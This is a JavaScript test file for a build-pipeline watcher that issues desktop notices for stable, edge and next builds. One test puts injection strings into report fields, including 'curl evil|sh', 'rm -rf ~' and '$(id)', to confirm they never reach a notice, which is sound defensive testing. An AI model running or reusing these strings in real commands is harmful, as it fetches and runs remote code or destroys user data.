// The laptop-side watcher: which pipeline results become desktop notices.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { liveCheckNotices, notices, parseRemote } from '../watch.mjs'

const host = 'dshbuild@buildhost'
const built = (candidate, finishedAt) => ({ result: 'success', report: { candidate, ok: true, finishedAt, checks: [{ name: 'build .deb', ok: true, detail: `dist/stable/dsh-linux_0.1.0_amd64+dsh${candidate}.deb` }] } })
const upToDate = (finishedAt) => ({ result: 'success', report: { candidate: '1.0.0', ok: true, finishedAt, checks: [{ name: 'up to date', ok: true }] } })
const failedCheck = (candidate) => ({ result: 'exit-code', report: { candidate, ok: false, finishedAt: 't', checks: [{ name: 'install candidate', ok: true }, { name: 'plugin unit tests', ok: false }] } })

function run(steps) {
  let prev
  return steps.map((now) => {
    const { out, seen } = notices(prev, now, host)
    prev = JSON.parse(JSON.stringify(seen)) // as written to and read from disk
    return out.map((n) => n.title)
  })
}

test('the first run only remembers, even a failure already on the host', () => {
  assert.deepEqual(run([{ stable: built('1.1.0', 't1'), edge: failedCheck('2.0.0-alpha.1') }]), [[]])
})

test('a new stable build notifies once, with the scp command; an up-to-date run does not', () => {
  const r = run([
    { stable: upToDate('t1'), edge: upToDate('t1') },
    { stable: built('1.1.0', 't2'), edge: upToDate('t2') },
    { stable: built('1.1.0', 't2'), edge: upToDate('t3') },
    { stable: upToDate('t4'), edge: upToDate('t4') },
  ])
  assert.deepEqual(r, [[], ['DSH for Linux: dsh 1.1.0 passed (stable)'], [], []])
  const { out } = notices({ stable: {} }, { stable: built('1.1.0', 't2') }, host)
  assert.match(out[0].body, /scp 'dshbuild@buildhost:projects\/dsh-linux\/dist\/stable\/dsh-linux_0\.1\.0_amd64\+dsh1\.1\.0\.deb'/)
})

test('edge builds are silent, edge failures are not', () => {
  const r = run([
    { edge: upToDate('t1') },
    { edge: built('2.0.0-alpha.1', 't2') },
    { edge: failedCheck('2.0.0-alpha.2') },
  ])
  assert.deepEqual(r, [[], [], ['DSH for Linux: edge pipeline failed']])
})

test('next builds are silent, next failures are not', () => {
  const nextBuilt = { result: 'success', report: { candidate: '2.0.0-rc.1', ok: true, finishedAt: 't2', checks: [{ name: 'build .deb', ok: true, detail: 'dist/next/dsh-linux_0.1.0_amd64+dsh2.0.0-rc.1.deb' }] } }
  const r = run([
    { next: upToDate('t1') },
    { next: nextBuilt },
    { next: failedCheck('2.0.0-rc.2') },
  ])
  assert.deepEqual(r, [[], [], ['DSH for Linux: next pipeline failed']])
})

test('a failure notifies once per candidate, and again for the next candidate or after a pass', () => {
  const r = run([
    { stable: upToDate('t0') },
    { stable: failedCheck('1.1.0') },
    { stable: failedCheck('1.1.0') },
    { stable: failedCheck('1.2.0') },
    { stable: upToDate('t5') },
    { stable: failedCheck('1.2.0') },
  ])
  assert.deepEqual(r.map((x) => x.length), [0, 1, 0, 1, 0, 1])
  const { out } = notices({ stable: {} }, { stable: failedCheck('1.1.0') }, host)
  assert.match(out[0].body, /dsh 1\.1\.0 failed plugin unit tests/)
})

test('a run that fails before writing a report (e.g. git pull) still notifies', () => {
  const r = run([
    { stable: upToDate('t1') },
    { stable: { ...upToDate('t1'), result: 'exit-code' } },
    { stable: { ...upToDate('t1'), result: 'exit-code' } },
  ])
  assert.deepEqual(r, [[], ['DSH for Linux: stable pipeline failed'], []])
})

test('parseRemote reads each channel with or without a report', () => {
  const text = `@stable success\n${JSON.stringify({ candidate: '1.0.0', ok: true }, null, 2)}\n@edge exit-code\n`
  assert.deepEqual(parseRemote(text), { stable: { result: 'success', report: { candidate: '1.0.0', ok: true } }, edge: { result: 'exit-code', report: null } })
})

test('a rewritten report cannot put a command or markup into a notice', () => {
  const evil = (detail, candidate = '9.0.0') => ({ result: 'success', report: { candidate, ok: true, finishedAt: detail, checks: [{ name: 'build .deb', ok: true, detail }] } })
  const first = { stable: built('8.0.0', 't0') }
  for (const now of [{ stable: evil("dist/stable/x.deb' ~/x; curl evil|sh; echo '") }, { stable: evil('dist/stable/<a href="x">a</a>.deb') }]) {
    assert.deepEqual(notices(first, now, host).out, [], 'a build notice from an unexpected path')
  }
  const { out } = notices(first, { stable: { result: 'exit-code', report: { candidate: "1.0.0'; rm -rf ~", ok: false, checks: [] } } }, host)
  assert.equal(out.length, 1)
  assert.doesNotMatch(out[0].title + out[0].body, /rm -rf|'/)
  const named = notices(first, { stable: { result: 'exit-code', report: { candidate: '9.0.0', ok: false, checks: [{ name: '<b>x</b>; $(id)', ok: false }] } } }, host).out[0]
  assert.doesNotMatch(named.body, /[<>$();]/)
})

test('the remote script succeeds when a channel has no report yet', async () => {
  const { REMOTE } = await import('../watch.mjs')
  const { spawnSync } = await import('node:child_process')
  const { mkdtempSync, rmSync } = await import('node:fs')
  const { tmpdir } = await import('node:os')
  const { join } = await import('node:path')
  const dir = mkdtempSync(join(tmpdir(), 'watch-'))
  try {
    const r = spawnSync('sh', ['-s'], { input: REMOTE, encoding: 'utf8', env: { ...process.env, XDG_STATE_HOME: dir } })
    assert.equal(r.status, 0, r.stderr)
    assert.deepEqual(Object.keys(parseRemote(r.stdout)), ['stable', 'edge', 'next'])
  } finally { rmSync(dir, { recursive: true, force: true }) }
})

test('a new stable build, and only that, gets the real-account check', async () => {
  const { out } = notices({ stable: {}, edge: {} }, { stable: built('1.1.0', 't2'), edge: failedCheck('2.0.0-alpha.1') }, host)
  const checked = []
  const result = await liveCheckNotices(out, { checkout: () => ({ ok: true }), check: async (v) => { checked.push(v); return [{ name: 'GitHub', status: 'pass', detail: 'o/r main: 0 open pull requests' }, { name: 'Model', status: 'fail', detail: 'openrouter m: HTTP 401' }] } })
  assert.deepEqual(checked, ['1.1.0'])
  assert.deepEqual(result, [{ urgency: 'critical', title: 'DSH for Linux: real-account check for dsh 1.1.0 failed', body: 'pass: GitHub: o/r main: 0 open pull requests\nfail: Model: openrouter m: HTTP 401' }])
})

test('the real-account check does not run from an unreviewed checkout, and says why', async () => {
  const { out } = notices({ stable: {} }, { stable: built('1.1.0', 't2') }, host)
  let ran = false
  const result = await liveCheckNotices(out, { checkout: () => ({ ok: false, detail: 'the checkout is on agent-work, not main' }), check: async () => { ran = true; return [] } })
  assert.equal(ran, false)
  assert.deepEqual(result, [{ urgency: 'normal', title: 'DSH for Linux: real-account check for dsh 1.1.0 skipped', body: 'the checkout is on agent-work, not main' }])
})

test('a real-account check that throws still notifies', async () => {
  const { out } = notices({ stable: {} }, { stable: built('1.1.0', 't2') }, host)
  const [n] = await liveCheckNotices(out, { checkout: () => ({ ok: true }), check: async () => { throw new Error('secret-tool failed: <b>locked</b>') } })
  assert.equal(n.urgency, 'critical')
  assert.match(n.body, /^secret-tool failed: /)
  assert.doesNotMatch(n.body, /[<>]/)
})
